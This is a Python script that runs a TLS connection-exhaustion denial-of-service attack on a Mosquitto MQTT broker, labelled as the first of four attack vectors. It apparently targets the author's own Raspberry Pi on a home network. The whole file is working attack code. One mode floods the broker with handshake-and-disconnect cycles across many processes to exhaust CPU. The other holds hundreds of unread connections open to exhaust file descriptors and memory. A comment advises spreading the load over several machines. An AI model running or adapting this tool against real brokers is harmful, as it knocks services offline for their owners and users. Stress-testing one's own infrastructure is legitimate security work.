#!/usr/bin/env python3
"""connection_exhaustion.py. Runs on Mac, targets Pi mosquitto.

Vector 1/4: TLS connection exhaustion (MQTT 3.1.1).

Two modes:
  CHURN (CHURN=True) - connect/disconnect as fast as possible from many
     processes x threads. Each attempt pays a full TLS handshake + MQTT CONNECT
     (so the broker runs the dynsec auth / role lookup), then drops. Targets CPU.
  HOLD (CHURN=False) - open many connections and keep them open, never reading.
     Targets file descriptors / memory. mosquitto.conf sets no max_connections.

Preflight: one MQTT 3.1.1 CONNACK check before the swarm starts.
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process
from multiprocessing.synchronize import Event as EventType
from typing import Any

import paho.mqtt.client as mqtt

BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

CHURN            = False                      # True: handshake flood; False: hold
PROCESSES        = (os.cpu_count() or 4) * 2  # OS processes (use every core)
WORKERS_PER_PROC = 40                         # churn: reconnect threads per process
CONNS_PER_PROC   = 50                         # hold: connections held per process
KEEPALIVE        = 3600                       # hold: high so sockets need no PINGREQ
STATS_INTERVAL   = 5                          # seconds between per-process stats


def get_password() -> str:
    """Read the guest password from $MQTT_GUEST_PASSWORD, or prompt for it if unset."""
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")

def make_client(cid: str, password: str) -> mqtt.Client:
    """paho MQTT 3.1.1 client with TLS + auth."""
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=cid,
                         clean_session=True,
                         reconnect_on_failure=False)
    client.username_pw_set(USER, password)
    client.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return client

def preflight(password: str) -> bool:
    """Verify TLS + authentication (CONNACK) once before launching the swarm."""
    state: dict[str, Any] = {"conn": None}
    got = threading.Event()

    def on_connect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        state["conn"] = reason_code
        got.set()

    client = make_client("preflight", password)
    client.on_connect = on_connect
    try:
        client.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}", file=sys.stderr, flush=True)
        return False
    client.loop_start()
    try:
        if not got.wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).", file=sys.stderr, flush=True)
        return True
    finally:
        client.loop_stop()
        try:
            client.disconnect()
        except Exception:
            pass

def _churn_worker(password: str, stop: EventType, stats: dict[str, int]) -> None:
    """One worker's job. Keeps connect -> disconnect new clients until stop is triggered"""
    while not stop.is_set():
        stats["attempts"] += 1
        client = None
        try:
            client = make_client("", password)       # empty id -> broker assigns, no clash
            client.connect(HOSTNAME, PORT, keepalive=10)
            stats["ok"] += 1
        except Exception:
            stats["failed"] += 1
            time.sleep(0.05)                    # backoff so a dead broker won't spin hot
        finally:
            # Disconnects successful clients
            if client is not None:
                try:
                    client.disconnect()
                except Exception:
                    pass

def _run_churn(proc_index: int, password: str, stop: EventType) -> None:
    """Run churn attack on one process with pid: proc_index. Run with 'WORKERS_PER_PROC' threads."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)   # Ctrl+C handled by main
    stats: list[dict[str, int]] = [dict(attempts=0, ok=0, failed=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_churn_worker, args=(password, stop, s), daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} churn workers running.", file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        a = sum(s["attempts"] for s in stats)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        rate = (ok - last_ok) / (now - last_t) if now > last_t else 0
        print(f"[proc {proc_index}] attempts={a} ok={ok} failed={f} "
              f"handshakes/s={rate:.0f}", file=sys.stderr, flush=True)
        last_t, last_ok = now, ok

def _run_hold(proc_index: int, password: str, stop: EventType) -> None:
    """Open 'CONNS_PER_PROC' connections and keep them open for process pid: proc_index, never reading."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    clients: list[mqtt.Client] = []
    for _ in range(CONNS_PER_PROC):
        if stop.is_set():
            break
        try:
            client = make_client("", password)
            client.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
            clients.append(client)       # no loop: socket held, CONNACK left unread
        except Exception as e:
            print(f"[proc {proc_index}] open error: {type(e).__name__}: {e}", file=sys.stderr, flush=True)
    print(f"[proc {proc_index}] holding {len(clients)} connections.", file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
    for client in clients:
        try:
            client.disconnect()
        except Exception:
            pass

def main() -> None:
    password = get_password()
    per_proc = WORKERS_PER_PROC if CHURN else CONNS_PER_PROC
    total = PROCESSES * per_proc
    mode = "CHURN (handshake flood)" if CHURN else f"HOLD ({total} conns)"

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Mode     : {mode}", file=sys.stderr, flush=True)
    print(f" Fan-out  : {PROCESSES} procs x {per_proc}/proc = {total}", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    target = _run_churn if CHURN else _run_hold
    procs = [Process(target=target, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {PROCESSES} processes up. Ctrl+C to stop.", file=sys.stderr, flush=True)
    # For counts past one host's `ulimit -n`, raise it or spread over machines.
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()

if __name__ == "__main__":
    main()
